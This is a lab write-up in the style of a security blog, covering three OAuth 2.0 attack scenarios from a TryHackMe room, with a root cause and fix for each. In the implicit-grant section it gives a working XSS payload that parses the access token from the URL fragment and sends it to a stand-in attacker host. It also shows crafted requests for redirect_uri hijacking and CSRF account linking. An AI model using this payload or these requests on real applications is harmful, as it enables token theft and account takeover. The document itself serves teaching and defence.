---
title: "TryHackMe: OAuth 2.0 Vulnerabilities"
description: "Three OAuth exploitation scenarios — redirect_uri manipulation, missing-state CSRF/account-linking, and implicit-grant token theft via stored XSS — plus the one fix that closes each."
date: 2026-12-06
categories: [TryHackMe, Web]
tags: [oauth, authentication, access-control, xss, csrf]
severity: High
draft: false
---

<!--
  Based on the author's own notes from the TryHackMe OAuth 2.0 Security room
  (see https://github.com/0xenamulhq/WEB1-Certification-Preparation,
  WEB1-Path/01-Authentication/04.Oauth-Vulns.md). The source notes describe a
  self-contained lab environment in general terms (component roles, request
  shapes), so this write-up stays at the same conceptual level rather than
  inventing specifics that weren't actually captured.
-->

## Overview

| | |
|---|---|
| **Framework** | OAuth 2.0 (RFC 6749) |
| **Flows covered** | Authorization Code, Implicit, Resource Owner Password Credentials, Client Credentials |
| **Vulnerabilities** | Authorization-code theft via `redirect_uri` manipulation; CSRF via missing `state`; implicit-grant token theft via stored XSS |
| **Root causes** | Loose redirect validation, missing session-bound `state`, browser-exposed tokens combined with an unrelated output-encoding bug |

## Background

OAuth 2.0 is an authorization framework, not an authentication protocol — a distinction that matters, because most real-world OAuth bugs aren't cryptographic weaknesses, they're flow-validation steps that an implementation quietly skipped. Four parties take part: the **resource owner** (the user), the **client** (the app requesting access), the **authorization server** (which authenticates the user and issues tokens), and the **resource server** (which accepts those tokens). Two parameters do almost all the security-relevant work in the flow: `redirect_uri`, which tells the authorization server where to send the response, and `state`, which binds that response back to the session that originally requested it.

## Scenario 1: redirect_uri manipulation → authorization-code capture

When an authorization server validates `redirect_uri` loosely — accepting an untrusted subdomain, a substring match, or any unregistered destination at all — an attacker crafts an authorization request with `redirect_uri` pointed at a host they control:

```http
GET /oauthdemo/oauth_login/?redirect_uri=http://attacker-controlled.example/callback HTTP/1.1
Host: auth.example.com
```

When the victim authenticates and approves, the authorization server's 302 redirect carries the one-time authorization code to the attacker's page instead of the legitimate client:

```http
HTTP/1.1 302 Found
Location: http://attacker-controlled.example/callback?code=AUTHORIZATION_CODE
```

A few lines of JavaScript on that page read the code off `window.location.search` and exfiltrate it. Capturing the code isn't automatically a full compromise — a code that's short-lived, single-use, bound to the registered `redirect_uri`, and protected by PKCE still requires the attacker to hold the original `code_verifier` to redeem it. That's exactly why exact-match redirect validation and PKCE are treated as complementary defences rather than alternatives to each other.

## Scenario 2: missing state → CSRF-driven account linking

This scenario is easy to misread, because the attacker isn't stealing the victim's code — they're using their *own*. The attacker logs into the client application as themselves, triggers an OAuth flow (e.g. a "sync my contacts" feature), and obtains a valid authorization code tied to their own external account. They then get the victim's browser — already authenticated to the client app — to visit a crafted callback URL carrying that code:

```http
GET /callbackcsrf.php?code=ATTACKERS_OWN_AUTH_CODE HTTP/1.1
Host: client.example.com
Cookie: session=VICTIM_SESSION
```

If the client never generated or never validates a `state` value, it has no way to tell this authorization response wasn't the one it originally issued for this session — so it processes the attacker's code using the victim's authenticated session, potentially linking the attacker's external OAuth identity to the victim's account. The impact from there depends entirely on what the application lets a linked account do.

## Scenario 3: implicit grant + stored XSS → bearer token theft

`response_type=token` (the Implicit Grant) returns the access token directly in the URL fragment rather than as an exchangeable code:

```text
http://client.example.com/callback.php#access_token=ABC123&token_type=Bearer
```

The fragment never reaches the server — but any JavaScript running on that page can read it via `window.location.hash`. If the same application has an unrelated stored-XSS flaw (user-submitted content echoed back without output encoding), an attacker's stored payload runs in the victim's browser on the callback page, parses the fragment, and exfiltrates the token with a simple image-beacon request that needs no CORS exception:

```javascript
var hash = window.location.hash.substr(1);
var params = hash.split('&').reduce(function (res, item) {
  var [k, v] = item.split('=');
  res[k] = v;
  return res;
}, {});
new Image().src = 'https://attacker.example/steal?token=' + params.access_token;
```

Neither bug alone is catastrophic on its own terms; combined, the fragment-exposed token and the stored-XSS sink complete a full token-theft chain.

## Root cause and the fix for each

| Scenario | Root cause | Fix |
|---|---|---|
| redirect_uri manipulation | Substring/wildcard match instead of exact registered-URI match | Exact-match `redirect_uri` validation; reject anything not pre-registered |
| Missing-state CSRF | No `state` generated, stored, or validated per session | Generate a random `state`, bind it to the session, validate on return, reject mismatches |
| Implicit grant + XSS | Token exposed in URL fragment, plus an unescaped output sink elsewhere | Retire the implicit grant for Authorization Code + PKCE; fix the output-encoding bug independently |

## Takeaways

- None of these three bugs lives in OAuth's cryptography — each is a validation step the spec makes *possible* to skip, not one a secure implementation can actually afford to.
- `redirect_uri` is the single most attacked OAuth parameter; exact-match validation is non-negotiable.
- A missing `state` parameter is a CSRF bug wearing an OAuth costume — test for it the same way you'd test any other CSRF-protected flow.
- The implicit grant's biggest danger isn't the flow itself, it's what else on that origin can read `window.location.hash` — which is why it's deprecated in favor of Authorization Code + PKCE for every client type today.

## See also

The private study workspace's OAuth 2.0 page covers the full protocol (flows, PKCE, OpenID Connect boundaries) along with these three scenarios in more depth.
